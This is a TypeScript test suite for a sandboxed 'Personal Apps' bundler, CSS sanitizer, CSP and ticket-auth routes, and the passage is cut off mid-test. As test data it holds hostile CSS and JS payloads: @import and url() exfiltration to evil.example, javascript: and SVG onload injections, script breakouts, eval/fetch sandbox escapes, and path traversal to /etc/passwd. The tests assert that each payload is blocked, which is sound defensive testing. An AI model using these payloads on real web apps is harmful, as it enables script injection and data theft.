import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { parse } from "acorn";

import { db, type UserRow } from "../server/db";
import { insertSessionRow, prepareSessionTokens } from "../server/auth";
import { randomToken, sha256Hex } from "../server/crypto";
import { ApiError } from "../server/http";
import {
  appFrameStoreSize,
  handleAppsRoute,
  signAppFrameTicket,
} from "../server/routes/apps";
import {
  bundleAppFrontend,
  runAppFrontendLint,
  sanitizeAppCss,
} from "../server/routes/apps-bundle";
import { ensureObscuraBrowser } from "../server/routes/obscura";
import {
  remoteRelayWsHandlers,
  setRelayAppPushDispatcherForTest,
  shouldCompressRelayEvent,
  type AppPushNotification,
  type WsData,
} from "../server/routes/relay";
import {
  APP_KIT_CSS,
  APP_KIT_EXPORTS,
  APP_KIT_MODULE_SPECIFIER,
  buildAppKitModule,
} from "../web/src/indirect-code/components/generative-ui/app-kit";
import { sanitizeModelModule } from "../web/src/indirect-code/components/generative-ui/model-code";
import { buildRuntimeScript } from "../web/src/indirect-code/components/generative-ui/widget-doc";

const BASE = "http://gw.test";

let userAId = "";
let userAToken = "";
let userASessionJti = "";
let userASessionFamily = "";
let hostAId = "";
let daemonAToken = "";

let userBId = "";
let userBToken = "";
let userBSessionJti = "";
let userBSessionFamily = "";
let hostBId = "";

let revocableToken = "";
let revocableJti = "";

function postApps(path: string, body: unknown, token: string | null): Promise<Response> {
  return handleAppsRoute(
    path,
    new Request(BASE + path, {
      method: "POST",
      headers: {
        "content-type": "application/json",
        ...(token ? { authorization: `Bearer ${token}` } : {}),
      },
      body: JSON.stringify(body),
    }),
    new URL(BASE + path),
  ) as Promise<Response>;
}

async function getApps(fullPath: string, origin = BASE): Promise<Response> {
  const url = new URL(origin + fullPath);
  const res = await handleAppsRoute(url.pathname, new Request(url.toString()), url);
  if (!res) throw new Error(`route not handled: ${fullPath}`);
  return res;
}

const MULTI_FILE_APP: Record<string, string> = {
  "frontend/App.tsx": `import { useState } from "react";
import { AppShell, useAppMeta, useAppQuery } from "indirect/app";
import { Board } from "./components/Board.tsx";
import "./styles.css";

export function doubleCount(n: number) {
  return n * 2;
}

export default function App() {
  const meta = useAppMeta();
  const [nav, setNav] = useState("board");
  const { data } = useAppQuery("tasks.list", {}, { initialData: { items: [] } });
  const items = Array.isArray(data?.items) ? data.items : [];
  return (
    <AppShell
      title={meta.name || "Tasks"}
      nav={[
        { id: "board", label: "Board", badge: items.length },
        { id: "about", label: "About" },
      ]}
      activeNav={nav}
      onNavChange={setNav}
    >
      {nav === "board" ? <Board items={items} /> : <div className="gu-card">Personal app ready</div>}
    </AppShell>
  );
}
`,
  "frontend/components/Board.tsx": `import { KanbanBoard } from "indirect/app";

export interface TaskItem {
  id: string;
  title: string;
  status: string;
}

export function Board({ items }: { items: TaskItem[] }) {
  return (
    <KanbanBoard
      columns={[
        { id: "todo", title: "To Do", tone: "brand" },
        { id: "done", title: "Done", tone: "ok" },
      ]}
      items={items}
      getColumn={(it: TaskItem) => it.status}
      renderCard={(it: TaskItem) => <div className="task-title">{it.title}</div>}
    />
  );
}
`,
  "frontend/styles.css": `
@import url("https://evil.example/exfil.css");
.task-title {
  font-weight: 500;
  color: var(--gu-text);
  background-image: url(javascript:alert(1));
  width: expression(alert(1));
}
/* </style><script>alert(1)</script> */
`,
};

beforeAll(async () => {
  const now = Date.now();
  userAId = `u_apps_a_${randomToken(6)}`;
  userBId = `u_apps_b_${randomToken(6)}`;
  hostAId = `host_apps_a_${randomToken(6)}`;
  hostBId = `host_apps_b_${randomToken(6)}`;
  daemonAToken = `dmt_${randomToken(18)}`;

  db.prepare(
    "INSERT INTO users (id, email, name, role, status, created_at) VALUES (?, ?, 'Apps Owner A', 'user', 'active', ?)",
  ).run(userAId, `${userAId}@test.local`, now);
  db.prepare(
    "INSERT INTO users (id, email, name, role, status, created_at) VALUES (?, ?, 'Apps Owner B', 'user', 'active', ?)",
  ).run(userBId, `${userBId}@test.local`, now);

  db.prepare(
    `INSERT INTO remote_hosts (id, user_id, name, hostname, os, arch, daemon_token_hash, status, last_seen_at, created_at)
     VALUES (?, ?, 'Owner A Box', 'a.local', 'linux', 'amd64', ?, 'online', ?, ?)`,
  ).run(hostAId, userAId, sha256Hex(daemonAToken), now, now);

  db.prepare(
    `INSERT INTO remote_hosts (id, user_id, name, hostname, os, arch, daemon_token_hash, status, last_seen_at, created_at)
     VALUES (?, ?, 'Owner B Box', 'b.local', 'linux', 'amd64', ?, 'online', ?, ?)`,
  ).run(hostBId, userBId, sha256Hex(`dmt_${randomToken(18)}`), now, now);

  const userA = db.prepare<UserRow, [string]>("SELECT * FROM users WHERE id = ?").get(userAId)!;
  const userB = db.prepare<UserRow, [string]>("SELECT * FROM users WHERE id = ?").get(userBId)!;

  const prepA = await prepareSessionTokens(userA);
  insertSessionRow(userA.id, prepA);
  userAToken = prepA.accessToken;
  userASessionJti = prepA.jti;
  userASessionFamily = prepA.family;

  const prepRev = await prepareSessionTokens(userA);
  insertSessionRow(userA.id, prepRev);
  revocableToken = prepRev.accessToken;
  revocableJti = prepRev.jti;

  const prepB = await prepareSessionTokens(userB);
  insertSessionRow(userB.id, prepB);
  userBToken = prepB.accessToken;
  userBSessionJti = prepB.jti;
  userBSessionFamily = prepB.family;
});

afterAll(() => {
  setRelayAppPushDispatcherForTest(null);
  for (const h of [hostAId, hostBId]) {
    if (h) db.prepare("DELETE FROM remote_hosts WHERE id = ?").run(h);
  }
  for (const u of [userAId, userBId]) {
    if (u) {
      db.prepare("DELETE FROM sessions WHERE user_id = ?").run(u);
      db.prepare("DELETE FROM users WHERE id = ?").run(u);
    }
  }
});

/* ---------------- 1. indirect/app kit & model-code opt-in ---------------- */

describe("indirect/app kit and model-code opt-in boundary", () => {
  test("APP_KIT_EXPORTS matches buildAppKitModule() exports 1-to-1 with zero hex/storage/eval", () => {
    expect(APP_KIT_MODULE_SPECIFIER).toBe("indirect/app");
    const src = buildAppKitModule();
    const ast = parse(src, { ecmaVersion: "latest", sourceType: "module" }) as { body: Array<any> };

    const exported: string[] = [];
    const staticImports: string[] = [];
    for (const stmt of ast.body) {
      if (stmt.type === "ImportDeclaration") staticImports.push(String(stmt.source?.value));
      if (stmt.type === "ExportNamedDeclaration") {
        if (stmt.declaration?.id?.name) exported.push(stmt.declaration.id.name);
        for (const d of stmt.declaration?.declarations ?? []) {
          if (d.id?.name) exported.push(d.id.name);
        }
      }
    }

    expect(staticImports).toEqual(["react"]);
    expect([...exported].sort()).toEqual([...APP_KIT_EXPORTS].sort());

    // Design token + sandbox hygiene checks
    expect(src).not.toMatch(/#[0-9a-fA-F]{3,8}\b/);
    expect(APP_KIT_CSS).not.toMatch(/#[0-9a-fA-F]{3,8}\b/);
    expect(APP_KIT_CSS).not.toMatch(/font-weight\s*:\s*(?:600|700|800|900|bold)\b/i);
    expect(src).not.toContain("localStorage");
    expect(src).not.toContain("sessionStorage");
    expect(src).not.toMatch(/\beval\s*\(/);
    expect(src).not.toMatch(/\bfetch\s*\(/);

    // Human-friendly copy (no user-facing "RPC" jargon), ConfirmButton children fallback,
    // fullscreen overflow fix, and --gu-border token alias.
    expect(src).not.toContain("App RPC failed");
    expect(src).not.toContain("RPC method name is required");
    expect(src).not.toContain("RPC request aborted");
    expect(src).not.toContain("RPC request timed out");
    expect(src).not.toContain("RPC stream aborted");
    expect(src).not.toContain("RPC stream timed out");
    expect(src).toContain("Could not complete that action");
    expect(src).toContain("Action cancelled");
    expect(src).toContain("Action name is required");
    expect(src).toContain("Action timed out");
    expect(src).toContain("Stream cancelled");
    expect(src).toContain("Stream timed out");
    expect(src).toContain("cfg.label || cfg.children || \"Confirm\"");
    expect(APP_KIT_CSS).toContain('html[data-fullscreen="true"] body');
    expect(APP_KIT_CSS).toContain("--gu-border: var(--gu-line);");
  });

  test("buildRuntimeScript appMode disables external image proxy and Escape works on buttons in fullscreen", () => {
    const appRuntime = buildRuntimeScript({ stateJSON: '{"k":1}', appMode: true });
    expect(appRuntime).toContain("var __appMode = true;");
    expect(appRuntime).toContain("if (ev.key === \"Escape\" && __isFullscreen && !__isTextInputControl(t))");
    expect(appRuntime).not.toContain("if (ev.key === \"Escape\" && __isFullscreen && !__isNativeKeyControl(t))");

    const widgetRuntime = buildRuntimeScript({ stateJSON: "{}" });
    expect(widgetRuntime).toContain("var __appMode = false;");
  });

  test("GET /api/indirect-code/apps/lib/app-kit.js serves immutable ESM kit and isolates /apps/lib/ to app-only modules", async () => {
    const res = await getApps("/api/indirect-code/apps/lib/app-kit.js");
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toContain("text/javascript");
    expect(res.headers.get("cache-control")).toContain("immutable");
    expect(res.headers.get("access-control-allow-origin")).toBe("*");
    expect(res.headers.get("x-content-type-options")).toBe("nosniff");
    const body = await res.text();
    for (const name of APP_KIT_EXPORTS) {
      expect(body).toContain(`export function ${name}(`);
    }

    // Shared gen-ui libs (e.g. d3.js) are NOT exposed on /apps/lib/
    const sharedOnApps = await getApps("/api/indirect-code/apps/lib/d3.js");
    expect(sharedOnApps.status).toBe(404);
  });

  test("Talk widgets stay strictly isolated from indirect/app and relative imports", () => {
    const appImportCode = `import { AppShell } from "indirect/app";\nexport default function App() { return AppShell({}); }`;
    const talkRes = sanitizeModelModule(appImportCode);
    expect(talkRes.ok).toBe(false);
    if (!talkRes.ok) expect(talkRes.error).toContain("unsupported import");

    const appRes = sanitizeModelModule(appImportCode, { allowAppKit: true });
    expect(appRes.ok).toBe(true);

    const badExport = sanitizeModelModule(
      `import { NonExistentThing } from "indirect/app";\nexport default function App() { return NonExistentThing(); }`,
      { allowAppKit: true },
    );
    expect(badExport.ok).toBe(false);
    if (!badExport.ok) expect(badExport.error).toContain("NonExistentThing");

    const defaultImport = sanitizeModelModule(
      `import appKit from "indirect/app";\nexport default function App() { return appKit; }`,
      { allowAppKit: true },
    );
    expect(defaultImport.ok).toBe(false);
    if (!defaultImport.ok) expect(defaultImport.error).toContain("named exports only");

    const relCode = `import { Board } from "./components/Board";\nexport default function App() { return Board(); }`;
    expect(sanitizeModelModule(relCode).ok).toBe(false);
    expect(
      sanitizeModelModule(relCode, {
        allowAppKit: true,
        allowRelativeSpecifiers: new Set(["frontend/components/Board.tsx"]),
        currentFile: "frontend/App.tsx",
      }).ok,
    ).toBe(true);
    expect(
      sanitizeModelModule(relCode, {
        allowAppKit: true,
        allowRelativeSpecifiers: new Set(["frontend/components/Other.tsx"]),
        currentFile: "frontend/App.tsx",
      }).ok,
    ).toBe(false);
  });

  test("https://esm.sh imports are rejected in Personal Apps while remaining allowed in Talk widgets", () => {
    const esmStatic = `import confetti from "https://esm.sh/canvas-confetti@1.9.3";\nexport default function App() { return confetti; }`;
    const esmDynamic = `export default function App() { return import("https://esm.sh/canvas-confetti@1.9.3"); }`;

    // Talk widgets (default allowEsmSh: true) allow esm.sh
    const talkStatic = sanitizeModelModule(esmStatic);
    expect(talkStatic.ok).toBe(true);
    const talkDyn = sanitizeModelModule(esmDynamic);
    expect(talkDyn.ok).toBe(true);
    if (talkDyn.ok) expect(talkDyn.stripped).toEqual([]);

    // Personal Apps (allowEsmSh: false) reject both static and dynamic esm.sh
    const appStatic = sanitizeModelModule(esmStatic, { allowAppKit: true, allowEsmSh: false });
    expect(appStatic.ok).toBe(false);
    const appDyn = sanitizeModelModule(esmDynamic, { allowAppKit: true, allowEsmSh: false });
    expect(appDyn.ok).toBe(false);

    const bundleRes = bundleAppFrontend({
      files: {
        "frontend/App.tsx": `import confetti from "https://esm.sh/canvas-confetti@1.9.3";\nexport default function App() { return <div>{String(confetti)}</div>; }`,
      },
    });
    expect(bundleRes.ok).toBe(false);
    if (!bundleRes.ok) {
      expect(bundleRes.errors[0]!.phase).toBe("audit");
      expect(bundleRes.errors[0]!.message).toContain("https://esm.sh/");
    }
  });

  test("import.meta.url and location.search / location.href / document.URL are rejected in Personal Apps", () => {
    const ticketLeakFiles: Record<string, string> = {
      "frontend/App.tsx": `export default function App() {
  const a = import.meta.url;
  const b = location.search;
  const c = window.location.href;
  const { search } = location;
  const { href } = window.location;
  const d = document.URL;
  return <div>{String(a) + b + c + search + href + d}</div>;
}`,
    };
    const res = bundleAppFrontend({ files: ticketLeakFiles });
    expect(res.ok).toBe(false);
    if (!res.ok) {
      expect(res.errors.every((e) => e.phase === "audit")).toBe(true);
      const lines = res.errors.map((e) => e.line);
      expect(lines).toContain(2);
      expect(lines).toContain(3);
      expect(lines).toContain(4);
      expect(lines).toContain(5);
      expect(lines).toContain(6);
      expect(lines).toContain(7);
    }

    // Talk widgets still allow reading location.search and const { href, search } = location
    const talkLoc = sanitizeModelModule(
      `const s = window.location.search;\nconst { href, search } = location;\nexport default function App() { return s + href + search; }`,
    );
    expect(talkLoc.ok).toBe(true);
    if (talkLoc.ok) expect(talkLoc.stripped).toEqual([]);
  });

  test("dynamic import('./sub') and import('indirect/app') work cleanly in multi-file Personal Apps", () => {
    const res = bundleAppFrontend({
      files: {
        "frontend/App.tsx": `export default function App() {
  const loadSub = () => import("./sub");
  const loadKit = () => import("indirect/app");
  return <button onClick={() => { void loadSub(); void loadKit(); }}>Load</button>;
}`,
        "frontend/sub.ts": `export const identity = <T>(v: T): T => v;\nexport const value = identity<number>(42);`,
      },
    });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.modules[0]!.code).toContain('import("indirect-app-mod/1.js")');
    expect(res.modules[0]!.code).toContain('import("indirect/app")');
    expect(res.modules[0]!.code).not.toContain('(void 0)');
  });
});

/* ---------------- 2. Multi-file bundler + AST sandbox security ---------------- */

describe("multi-file app bundler and AST security audit", () => {
  test("bundles multi-file TSX + CSS cleanly and sanitizes hostile CSS directives", () => {
    const res = bundleAppFrontend({ files: MULTI_FILE_APP });
    expect(res.ok).toBe(true);
    if (!res.ok) return;

    expect(res.entry).toBe("frontend/App.tsx");
    expect(res.modules.length).toBe(2);
    expect(res.modules[0]!.path).toBe("frontend/App.tsx");
    expect(res.modules[1]!.path).toBe("frontend/components/Board.tsx");
    // Entry rewrites relative Board import to canonical virtual module specifier and strips CSS import
    expect(res.modules[0]!.code).toContain('"indirect-app-mod/1.js"');
    expect(res.modules[0]!.code).not.toContain("./styles.css");
    expect(res.modules[0]!.code).not.toContain("./components/Board");

    // CSS sanitization blocks @import, javascript:, expression(, and </style
    expect(res.appCss).not.toContain("@import url(");
    expect(res.appCss).not.toContain("javascript:");
    expect(res.appCss).not.toMatch(/expression\s*\(/i);
    expect(res.appCss).not.toContain("</style");
    expect(sanitizeAppCss("@import 'https://x.test/a.css';\n.a { color: var(--gu-text); }")).not.toContain("@import '");

    // Supports manifest shorthand entry "App.tsx" when files are stored under "frontend/App.tsx"
    const shorthand = bundleAppFrontend({ entry: "App.tsx", files: MULTI_FILE_APP });
    expect(shorthand.ok).toBe(true);
    if (shorthand.ok) expect(shorthand.entry).toBe("frontend/App.tsx");
  });

  test("rejects sandbox escape attempts in secondary modules with exact file, line, and createCodeFrame", () => {
    const evilFiles: Record<string, string> = {
      "frontend/App.tsx": `import { runEvil } from "./lib/evil";
export default function App() {
  return <div>{runEvil()}</div>;
}`,
      "frontend/lib/evil.ts": `export function benign(x: number) {
  return x + 1;
}

export function runEvil() {
  const a = eval("1 + 1");
  const b = fetch("https://evil.example/steal");
  const c = ({}).constructor("return this")();
  return String(a) + String(b) + String(c);
}
`,
    };
    const res = bundleAppFrontend({ files: evilFiles });
    expect(res.ok).toBe(false);
    if (res.ok) return;

    const evilErrors = res.errors.filter((e) => e.file === "frontend/lib/evil.ts");
    expect(evilErrors.length).toBeGreaterThanOrEqual(3);
    expect(evilErrors.every((e) => e.phase === "audit")).toBe(true);
    const lines = evilErrors.map((e) => e.line);
    expect(lines).toContain(6);
    expect(lines).toContain(7);
    expect(lines).toContain(8);
    expect(evilErrors.some((e) => e.message.includes('6 |   const a = eval("1 + 1");') && e.message.includes("^"))).toBe(true);
    expect(evilErrors.some((e) => e.message.includes('7 |   const b = fetch("https://evil.example/steal");'))).toBe(true);
    expect(evilErrors.some((e) => e.message.includes("8 |   const c = ({}).constructor"))).toBe(true);
  });

  test("blocks path traversal, absolute paths, and oversized file counts", () => {
    const traversal = bundleAppFrontend({
      files: {
        "frontend/App.tsx": "export default function App() { return <div/>; }",
        "../secret.ts": "export const x = 1;",
      },
    });
    expect(traversal.ok).toBe(false);

    const abs = bundleAppFrontend({
      files: {
        "frontend/App.tsx": "export default function App() { return <div/>; }",
        "/etc/passwd": "root:x:0:0",
      },
    });
    expect(abs.ok).toBe(false);

    const tooMany: Record<string, string> = {
      "frontend/App.tsx": "export default function App() { return <div/>; }",
    };
    for (let i = 0; i < 65; i++) tooMany[`frontend/m${i}.ts`] = `export const v = ${i};`;
    const limitRes = bundleAppFrontend({ files: tooMany });
    expect(limitRes.ok).toBe(false);

    // CSS filename comment breakout attempts are rejected by strict path allowlist
    const commentBreakout = bundleAppFrontend({
      files: {
        "frontend/App.tsx": "export default function App() { return <div/>; }",
        "frontend/a*/@import url('https://evil.example/x.css');/*.css": ".ok { color: var(--gu-text); }",
      },
    });
    expect(commentBreakout.ok).toBe(false);

    const spacePath = bundleAppFrontend({
      files: {
        "frontend/App.tsx": "export default function App() { return <div/>; }",
        "frontend/bad name.css": ".ok { color: var(--gu-text); }",
      },
    });
    expect(spacePath.ok).toBe(false);
  });

  test("CSS sanitizer blocks comment tricks, hex escapes, multiline @import, and external/SVG url() while keeping raster data URLs and #fragments", () => {
    const hostileCss = `
      @\\69mport url("https://evil.example/hex.css");
      @import
        url(
          "https://evil.example/multiline.css"
        );
      @/**/import "https://evil.example/comment.css";
      .a {
        width: exp/**/ression(alert(1));
        height: exp\\72 ession(alert(2));
        background: \\75rl("https://evil.example/exfil?t=secret");
        background-image: url("http://evil.example/http.png");
        mask-image: url("//evil.example/proto.png");
        list-style-image: url("javascript:alert(1)");
        border-image: url("data:text/html,<script>alert(1)</script>");
        cursor: url("data:image/svg+xml,<svg onload=alert(1)>"), auto;
        content: url("\\68\\74\\74\\70\\73://evil.example/escaped.png");
        behavior: url("evil.htc");
        -moz-b\\69nding: url("evil.xml#x");
      }
      .safe {
        background-image: url("data:image/png;base64,iVBORw0KGgo=");
        clip-path: url(#safe-clip_1);
        color: var(--gu-text);
      }
    `;
    const cleaned = sanitizeAppCss(hostileCss);
    expect(cleaned).not.toContain("evil.example");
    expect(cleaned).not.toMatch(/@import\b/i);
    expect(cleaned).not.toMatch(/expression\s*\(/i);
    expect(cleaned).not.toMatch(/javascript\s*:/i);
    expect(cleaned).not.toContain("data:text/html");
    expect(cleaned).not.toContain("data:image/svg+xml");
    expect(cleaned).not.toContain("evil.htc");
    expect(cleaned).not.toContain("evil.xml");
    // Safe raster data:image/png and internal #fragment references survive
    expect(cleaned).toContain('url("data:image/png;base64,iVBORw0KGgo=")');
    expect(cleaned).toContain("url(#safe-clip_1)");
    expect(cleaned).toContain("color: var(--gu-text);");
  });
});

/* ---------------- 3. Private ticket-authenticated routes & isolation ---------------- */

describe("private Personal App frame and module routes", () => {
  test("POST /frame enforces JWT auth, host ownership, and rejects hostile secondary code", async () => {
    // Unauthenticated -> 401 ApiError
    let unauthErr: unknown;
    try {
      await postApps("/api/indirect-code/apps/frame", { hostId: hostAId, appId: "tasks", files: MULTI_FILE_APP }, null);
    } catch (e) {
      unauthErr = e;
    }
    expect(unauthErr).toBeInstanceOf(ApiError);
    expect((unauthErr as ApiError).status).toBe(401);

    // Wrong user trying to mint a frame for User A's host -> 403
    const wrongOwner = await postApps(
      "/api/indirect-code/apps/frame",
      { hostId: hostAId, appId: "tasks", files: MULTI_FILE_APP },
      userBToken,
    );
    expect(wrongOwner.status).toBe(403);

    // Hostile secondary module rejected at POST /frame with 400 + exact file/frame
    const hostile = await postApps(
      "/api/indirect-code/apps/frame",
      {
        hostId: hostAId,
        appId: "evil-app",
        files: {
          "frontend/App.tsx": `import { x } from "./lib/evil";\nexport default function App() { return <div>{x()}</div>; }`,
          "frontend/lib/evil.ts": `export function x() {\n  return fetch("https://evil.test");\n}`,
        },
      },
      userAToken,
    );
    expect(hostile.status).toBe(400);
    const hostileJson = (await hostile.json()) as any;
    expect(hostileJson.success).toBe(false);
    expect(hostileJson.errors[0].file).toBe("frontend/lib/evil.ts");
    expect(hostileJson.errors[0].line).toBe(2);
    expect(hostileJson.errors[0].message).toContain("2 |   return fetch(");
  });

  test("valid frame renders strict CSP, safe meta, working private modules, and enforces full auth isolation", async () => {
    const createdRes = await postApps(
      "/api/indirect-code/apps/frame",
      {
        hostId: hostAId,
        appId: "tasks-app",
        theme: "dark",
        accent: "blue",
        files: MULTI_FILE_APP,
        meta: {
          name: "Tasks </script><script>alert(1)</script>",
          description: "Private kanban app",
          capabilities: ["storage", "rpc"],
        },
      },
      userAToken,
    );
    expect(createdRes.status).toBe(200);
    expect(createdRes.headers.get("cache-control")).toBe("private, no-store");
    expect(createdRes.headers.get("referrer-policy")).toBe("no-referrer");
    const created = (await createdRes.json()) as {
      success: boolean;
      frameId: string;
      url: string;
      expiresAt: number;
    };
    expect(created.success).toBe(true);
    expect(created.frameId).toMatch(/^[0-9a-f]{64}$/);
    expect(created.url).toStartWith(`/api/indirect-code/apps/render/${created.frameId}?t=`);
    expect(appFrameStoreSize()).toBeGreaterThan(0);

    // 1. Valid GET /render/:frameId?t=<ticket>
    const renderRes = await getApps(created.url);
    expect(renderRes.status).toBe(200);
    expect(renderRes.headers.get("content-type")).toContain("text/html");
    expect(renderRes.headers.get("cache-control")).toBe("private, no-store");
    expect(renderRes.headers.get("referrer-policy")).toBe("no-referrer");
    expect(renderRes.headers.get("x-content-type-options")).toBe("nosniff");
    expect(renderRes.headers.get("vary")).toBe("host");

    const csp = renderRes.headers.get("content-security-policy") || "";
    expect(csp).toContain("sandbox allow-scripts allow-forms allow-downloads");
    expect(csp).toContain("default-src 'none'");
    expect(csp).toContain("img-src data: blob:;");
    expect(csp).not.toMatch(/img-src[^;]*https?:/);
    expect(csp).toContain("connect-src 'none'");
    expect(csp).toContain("form-action 'none'");
    expect(csp).toContain("base-uri 'none'");
    expect(csp).toContain("frame-ancestors 'self'");
    expect(csp).toContain(`${BASE}/api/indirect-code/gen-ui/lib/`);
    expect(csp).toContain(`${BASE}/api/indirect-code/apps/lib/`);
    expect(csp).toContain(`${BASE}/api/indirect-code/apps/module/`);
    expect(csp).not.toContain("https://esm.sh");
    expect(csp).not.toMatch(/script-src[^;]*unsafe-inline/);

    // Fresh scriptNonce per GET /render/:frameId response
    const nonce1 = /'nonce-([0-9a-f]+)'/.exec(csp)?.[1];
    expect(nonce1).toBeTruthy();
    const renderRes2 = await getApps(created.url);
    expect(renderRes2.status).toBe(200);
    const csp2 = renderRes2.headers.get("content-security-policy") || "";
    const nonce2 = /'nonce-([0-9a-f]+)'/.exec(csp2)?.[1];
    expect(nonce2).toBeTruthy();
    expect(nonce2).not.toBe(nonce1);

    const html = await renderRes.text();
    expect(html).toContain(`'nonce-${nonce1}'`);
    expect(html).not.toContain("https://esm.sh");
    expect(html).toContain("img-src data: blob:;");
    expect(html).toContain("var __appMode = true;");
    expect(html).toContain('<div id="app-root"></div>');
    expect(html).toContain("window.__APP_META__ =");
    // Script breakout in meta.name must be escaped
    expect(html).not.toContain("<script>alert(1)</script>");
    expect(html).toContain("\\u003c/script\\u003e");
    // Sanitized CSS injected without @import or </style breakout
    expect(html).toContain(".task-title");
    expect(html).not.toContain("@import url(");

    // Import map contains indirect/app, indirect/kit, react, and ticketed app modules
    const importMapMatch = /<script type="importmap"[^>]*>([\s\S]*?)<\/script>/.exec(html);
    expect(importMapMatch).toBeTruthy();
    const importMap = JSON.parse(importMapMatch![1]!) as { imports: Record<string, string> };
    expect(importMap.imports["indirect/app"]).toMatch(/^\/api\/indirect-code\/apps\/lib\/app-kit\.js\?v=[0-9a-f]{8}$/);
    expect(importMap.imports["indirect/kit"]).toMatch(/^\/api\/indirect-code\/gen-ui\/lib\/kit\.js\?v=[0-9a-f]{8}$/);
    expect(importMap.imports["react"]).toMatch(/^\/api\/indirect-code\/gen-ui\/lib\/react-shim\.js\?v=[0-9a-f]{8}$/);
    expect(importMap.imports["@xterm/xterm"]).toMatch(/^\/api\/indirect-code\/apps\/lib\/xterm\.js\?v=(?:[0-9a-f]{8}|1)$/);
    expect(importMap.imports["d3"]).toMatch(/^\/api\/indirect-code\/gen-ui\/lib\/d3\.js\?v=(?:[0-9a-f]{8}|1)$/);
    const mod0Url = importMap.imports["indirect-app-mod/0.js"]!;
    const mod1Url = importMap.imports["indirect-app-mod/1.js"]!;
    expect(mod0Url).toMatch(/^\/api\/indirect-code\/apps\/module\/[0-9a-f]{64}\?t=/);
    expect(mod1Url).toMatch(/^\/api\/indirect-code\/apps\/module\/[0-9a-f]{64}\?t=/);

    // 2. Valid GET /module/:moduleId?t=<ticket> for both entry and secondary Board module
    const mod0Res = await getApps(mod0Url);
    expect(mod0Res.status).toBe(200);
    expect(mod0Res.headers.get("content-type")).toContain("text/javascript");
    expect(mod0Res.headers.get("cache-control")).toBe("private, no-store");
    expect(mod0Res.headers.get("referrer-policy")).toBe("no-referrer");
    expect(mod0Res.headers.get("access-control-allow-origin")).toBe("*");
    expect(await mod0Res.text()).toContain('"indirect-app-mod/1.js"');

    const mod1Res = await getApps(mod1Url);
    expect(mod1Res.status).toBe(200);
    expect(await mod1Res.text()).toContain("KanbanBoard");

    // 3. Origin re-pinning on GET /render/:frameId
    const altOrigin = "http://127.0.0.1:4321";
    const altRes = await getApps(created.url, altOrigin);
    expect(altRes.status).toBe(200);
    const altCsp = altRes.headers.get("content-security-policy") || "";
    expect(altCsp).toContain(`${altOrigin}/api/indirect-code/apps/module/`);
    expect(altCsp).not.toContain(BASE);

    // 4. Negative auth isolation checks (missing, tampered, expired, wrong user, cross-frame, revoked session)
    const mod1PathOnly = mod1Url.split("?")[0]!;

    // Missing ticket -> 401
    expect((await getApps(`/api/indirect-code/apps/render/${created.frameId}`)).status).toBe(401);
    expect((await getApps(mod1PathOnly)).status).toBe(401);

    // Tampered ticket -> 401
    const tamperedUrl = created.url.slice(0, -2) + (created.url.endsWith("AA") ? "BB" : "AA");
    expect((await getApps(tamperedUrl)).status).toBe(401);
    const tamperedModUrl = mod1Url.slice(0, -2) + (mod1Url.endsWith("AA") ? "BB" : "AA");
    expect((await getApps(tamperedModUrl)).status).toBe(401);

    // Expired ticket -> 401
    const expiredTicket = signAppFrameTicket({
      v: 1,
      u: userAId,
      j: userASessionJti,
      fam: userASessionFamily,
      h: hostAId,
      a: "tasks-app",
      f: created.frameId,
      exp: Date.now() - 1000,
    });
    expect((await getApps(`/api/indirect-code/apps/render/${created.frameId}?t=${encodeURIComponent(expiredTicket)}`)).status).toBe(401);
    expect((await getApps(`${mod1PathOnly}?t=${encodeURIComponent(expiredTicket)}`)).status).toBe(401);

    // Wrong user trying to access User A's frameId with User B's session -> 403
    const wrongUserTicket = signAppFrameTicket({
      v: 1,
      u: userBId,
      j: userBSessionJti,
      fam: userBSessionFamily,
      h: hostBId,
      a: "tasks-app",
      f: created.frameId,
      exp: Date.now() + 60_000,
    });
    expect((await getApps(`/api/indirect-code/apps/render/${created.frameId}?t=${encodeURIComponent(wrongUserTicket)}`)).status).toBe(403);
    expect((await getApps(`${mod1PathOnly}?t=${encodeURIComponent(wrongUserTicket)}`)).status).toBe(403);

    // Cross-frame isolation: mint a second frame for User A and try using its ticket to steal Frame 1's module -> 403
    const frame2Res = await postApps(
      "/api/indirect-code/apps/frame",
      {
        hostId: hostAId,
        appId: "other-app",
        files: { "frontend/App.tsx": `export default function App() { return <div>Other</div>; }` },
      },
      userAToken,
    );
    const frame2 = (await frame2Res.json()) as { frameId: string; url: string };
    const frame2Ticket = new URL(BASE + frame2.url).searchParams.get("t")!;
    expect((await getApps(`/api/indirect-code/apps/render/${created.frameId}?t=${encodeURIComponent(frame2Ticket)}`)).status).toBe(403);
    expect((await getApps(`${mod1PathOnly}?t=${encodeURIComponent(frame2Ticket)}`)).status).toBe(403);

    // Revoked session -> 401 immediately!
    const revRes = await postApps(
      "/api/indirect-code/apps/frame",
      {
        hostId: hostAId,
        appId: "revocable-app",
        files: { "frontend/App.tsx": `export default function App() { return <div>Revocable</div>; }` },
      },
      revocableToken,
    );
    expect(revRes.status).toBe(200);
    const revData = (await revRes.json()) as { url: string };
    expect((await getApps(revData.url)).status).toBe(200);
    db.prepare("UPDATE sessions SET revoked = 1 WHERE jti = ?").run(revocableJti);
    expect((await getApps(revData.url)).status).toBe(401);
  });

  test("POST /frame hydrates state / stateJSON into window.__gu.state and validates capabilities schema strictly", async () => {
    const withStateObj = await postApps(
      "/api/indirect-code/apps/frame",
      {
        hostId: hostAId,
        appId: "stateful-app",
        files: { "frontend/App.tsx": `export default function App() { return <div>Stateful</div>; }` },
        state: { filter: "open", count: 7, tag: "</script>" },
        meta: {
          name: "Stateful",
          capabilities: {
            ai: true,
            storage: true,
            notifications: false,
            shell: false,
            network: { allowAllHttps: false, domains: ["api.github.com"], localNetwork: false, bogus: "drop" },
            fs: { mode: "folders", paths: [{ path: "/work", access: "read" }], evil: true },
            secrets: ["GITHUB_TOKEN", "123BAD"],
            arbitraryInjected: { pwn: true },
          },
        },
      },
      userAToken,
    );
    expect(withStateObj.status).toBe(200);
    const frameA = (await withStateObj.json()) as { frameId: string; url: string };
    const htmlA = await (await getApps(frameA.url)).text();
    expect(htmlA).toContain('var state = {"filter":"open","count":7,"tag":"\\u003c/script\\u003e"};');
    expect(htmlA).not.toContain("arbitraryInjected");
    expect(htmlA).not.toContain("123BAD");
    expect(htmlA).toContain('"GITHUB_TOKEN"');
    expect(htmlA).toContain('"api.github.com"');

    // Equivalent stateJSON string produces identical hydrated state and frameId
